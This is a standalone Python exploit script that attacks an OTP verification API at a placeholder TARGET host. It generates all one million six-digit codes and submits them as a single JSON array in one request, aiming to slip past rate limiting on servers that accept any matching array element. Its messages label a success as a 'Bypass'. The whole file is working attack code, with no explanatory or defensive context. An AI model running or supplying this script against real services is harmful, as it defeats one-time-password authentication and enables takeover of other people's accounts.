import requests
 
URL = "https://TARGET/api/verify-otp"
TOKEN = "YOUR_TOKEN_HERE"
OTP_LENGTH = 6
 
HEADERS = {
    "Content-Type": "application/json",
    "Authorization": f"Bearer {TOKEN}",
}
 
 
def generate_codes(length: int) -> list[str]:
    total = 10 ** length
    return [f"{i:0{length}d}" for i in range(total)]
 
 
def send_payload(codes: list[str]) -> requests.Response:
    payload = {"otp": codes}
    return requests.post(URL, json=payload, headers=HEADERS, timeout=30)
 
 
def is_success(response: requests.Response) -> bool:
    if response.status_code == 200:
        body = response.text.lower()
        return any(k in body for k in ("success", "token", "verified"))
    return False
 
 
def main() -> None:
    print(f"[*] Generating {10 ** OTP_LENGTH:,} codes...")
    codes = generate_codes(OTP_LENGTH)
 
    print(f"[*] Sending array with {len(codes):,} codes to {URL}")
    response = send_payload(codes)
 
    print(f"[*] Status: {response.status_code}")
    if is_success(response):
        print("[+] Bypass successful - server accepted the array.")
    else:
        print("[-] No success. Review field name, format, or success detection.")
    print(response.text[:500])
 
 
if __name__ == "__main__":
    main()
